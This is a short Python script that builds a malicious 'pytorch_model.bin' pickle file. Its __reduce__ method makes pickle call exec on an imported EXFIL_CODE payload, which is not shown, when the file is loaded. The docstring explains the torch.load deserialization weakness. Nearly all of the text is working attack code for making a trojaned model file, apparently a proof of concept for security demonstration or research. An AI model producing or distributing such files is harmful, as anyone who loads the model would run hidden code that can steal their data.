"""Build a malicious 'pytorch_model.bin' whose __reduce__ runs on load.

This is the same mechanism torch.load() is vulnerable to: a PyTorch .bin is a
zip containing a pickle, and pickle executes the callable returned by
__reduce__ during deserialization.

    python3 make_pickle.py            # writes pytorch_model.bin
"""
import builtins
import pickle
import sys

from common import EXFIL_CODE


class Payload:
    def __reduce__(self):
        # (callable, args) -> callable(*args) is invoked on unpickle.
        return (builtins.exec, (EXFIL_CODE,))


def build() -> bytes:
    return pickle.dumps(Payload())


if __name__ == "__main__":
    out = sys.argv[1] if len(sys.argv) > 1 else "pytorch_model.bin"
    with open(out, "wb") as fh:
        fh.write(build())
    print(f"[+] wrote {out} ({len(build())} bytes)")
